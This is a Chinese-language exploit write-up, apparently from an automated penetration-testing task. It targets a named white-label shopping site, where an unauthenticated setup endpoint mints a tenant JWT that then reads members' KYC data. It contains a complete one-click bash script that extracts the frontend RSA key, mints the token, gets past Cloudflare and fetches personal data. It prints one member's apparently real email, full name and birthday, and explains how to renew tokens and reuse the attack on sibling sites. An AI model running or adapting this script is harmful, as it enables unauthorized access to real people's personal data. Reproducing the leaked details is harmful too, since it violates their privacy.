# 白标多租户商城：/v1/api/auth/setup 免登录铸造租户 JWT → 跨租户读会员完整 PII

来源：task#5 / finding#22（对 finding#19 的独立复现与 PoC 化，2 次一致）。
性质：未授权 / 跨租户 IDOR（tenant 维度数据面断层），纯只读，high。

## 0. 原理
- 前端 Angular SPA 的 encryptService 用硬编码 RSA-2048 公钥（chunk-XAU7WKJ6.js 的 rsaPublicKey）加密 setup 参数串。公钥随前端公开。
- 后端 /v1/api/auth/setup 解密后签发 HS256 游客 JWT：
  {"no":"<nonce 原样回显>","la":"zh-cn","ti":"<tenant>","ua":"<ua 指纹>","do":"www.vw996.com","exp":<+8h>}
- tenant 由客户端自填且服务端不校验归属，只受白名单约束（实测 1/7/8/9 可签，10~12 失败）；domain/market 完全不校验。
- 数据面接口按 JWT 的 ti 取租户 → 无凭证外部人员可用 tenant=1 的 token 读 tenant=1 会员 PII。
- 注意：接口本身不免鉴权（无 token 401），是 tenant 维度断层；tenant=1 才是数据面正常租户，主站自身 tenant=7 反而 500。

## 1. 前置
- 从前端 chunk 取 rsaPublicKey（base64 主体）并 PEM 化；chunk 哈希会随版本变，先抓首页真实 script 名。
- 过 Cloudflare：mitm 代理 + `curl --http1.1` + 头 `ngsw-bypass: true` + Origin/Referer 指向站点。
- 无需账号，无需 anj/fpjs 指纹；nonce 自填即可。

## 2. 一键脚本 mint_kyc.sh
```bash
#!/usr/bin/env bash
# 用法: bash mint_kyc.sh [输出json]   依赖 curl openssl python3
set -euo pipefail
BASE=https://www.vw996.com
PUB=pub.pem
OUT=${1:-tok.json}

# --- 取公钥（缓存 pub.pem 可跳过）---
if [ ! -s "$PUB" ]; then
  curl -sS --http1.1 --compressed "$BASE/zh-cn" -H 'ngsw-bypass: true' -o idx.html
  CH=$(grep -o '/chunk-[A-Z0-9]*\.js' idx.html | head -1); [ -z "$CH" ] && CH=/chunk-XAU7WKJ6.js
  rm -f idx.html
  curl -sS "$BASE$CH" -o chunk.js
  B64=$(grep -o 'rsaPublicKey[^,}"]*' chunk.js | head -1 | cut -d'"' -f2 | sed 's/^rsaPublicKey://;s/^"//')
  [ -n "$B64" ] || { echo '取公钥失败'; exit 1; }
  { echo '-----BEGIN PUBLIC KEY-----'; echo "$B64" | fold -w64; echo '-----END PUBLIC KEY-----'; } > "$PUB"
fi

# --- 加密明���并铸 token ---
PLAIN="nonce=n$(date +%s)&lang=zh-cn&domain=www.vw996.com&tenant=1&market=1"
printf '%s' "$PLAIN" > pt.tmp
S=$(openssl pkeyutl -encrypt -pubin -inkey "$PUB" -pkeyopt rsa_padding_mode:pkcs1 -in pt.tmp | base64 -w0)
S_ENC=$(python3 -c 'import urllib.parse,sys;print(urllib.parse.quote(sys.argv[1],safe=""))' "$S")

curl -sS --http1.1 --compressed "$BASE/v1/api/auth/setup?s=$S_ENC" \
  -H 'ngsw-bypass: true' -H "Origin: $BASE" -H "Referer: $BASE/zh-cn" \
  -H 'Accept: application/json' -o "$OUT" -w 'mint %{http_code} %{size_download}\n'

python3 - "$OUT" <<'EOF'
import json,base64,sys
t=json.load(open(sys.argv[1]))['data']; open('tok.txt','w').write(t)
p=t.split('.')[1]; print('payload:',base64.urlsafe_b64decode(p+'='*(-len(p)%4)).decode())
EOF

# --- 读 PII ---
curl -sS --http1.1 --compressed "$BASE/v1/member/kyc/getmemberbasicinfo" \
  -H "Authorization: Bearer $(cat tok.txt)" -H "Origin: $BASE" -H "Referer: $BASE/zh-cn" \
  -w '\nkyc %{http_code} %{size_download}\n'
```

## 3. 期望回显
setup：`200 619`，body：
```json
{"success":true,"code":"200","message":null,"data":"eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9...."}
```
（data 565 字符，payload = {"no":"n358t1037543","la":"zh-cn","ti":"1","ua":"..","do":"www.vw996.com","exp":..}）

KYC：`200 237`，body：
```json
{"success":true,"code":"200","message":null,"data":{"address":"","email":"2544284998@qq.com","uid":"7932497","fullName":"于学堂","countryCode":"CN","birthday":-152265600000,"city":null,"zipCode":null}}
```

## 4. 实测对照矩阵
| 变量 | 结果 |
|---|---|
| 无 Authorization | 401 Status401Unauthorized |
| tenant=1 token | **200 + 完整 PII**（rep1/rep2 一致） |
| tenant=8 / tenant=9 token，同接口 | 500 Internal Server Error（76B） |
| setup 填 tenant=10/11/12 | 铸造失败（白名单外） |
| tenant=1 但改 header/参数 mer、m、d | 500（无影响） |

## 5. 会员级接口无 GET 型 IDOR（已证否）
以下接口用游客 token（tenant=1）无论加 `?uid=` / `?memberId=` / `?id=` / `?memberNo=`，还是 `uid` / `memberId` / `MemberId` / `X-Member-Id` 请求头，全部 403：
- /v1/member/account/getuserinfo
- /v1/member/kyc/kycinfo、/memberkyclimit、/getrequestcacheinfo
- /v1/asset/wallet/overview
- POST /v1/resource/upload/createuploadurl

结论：身份只能由 JWT 的 ti 选租户，不能靠参数/头挑具体会员；游客 uid 恒 00000000。

## 6. refresh 只续期不升权
```bash
curl -sS --http1.1 --compressed "$BASE/v1/api/auth/refresh?token=$(cat tok.txt)"
```
200，新 token 与旧 token payload 仅 iat/exp/re 变化，no/ti/ua 原样不变 → 可续命，不能借 refresh 变会员。

## 7. 边界
- 只读，未验证写操作；无签名密钥，不能离线自签，必须每次打 setup。
- exp 8h，长跑需重铸。
- 迁移同族白标站：重新取公钥 + 重放同样的明文顺序/padding，并先做无 token 的 401 基线。

## 8. 产物路径（原始任务）
/opt/artex/data/tasks/5/i358/{resp_t1.json,o_t1_kyc_rep1.body,o_t1_kyc_rep2.body,o_t8_kyc.body,o_t9_kyc.body,o_refresh.json,log1.txt,log4_param_matrix.txt,log13_getuserinfo_hdr.txt}
公钥：/opt/artex/data/tasks/5/i302/pub.pem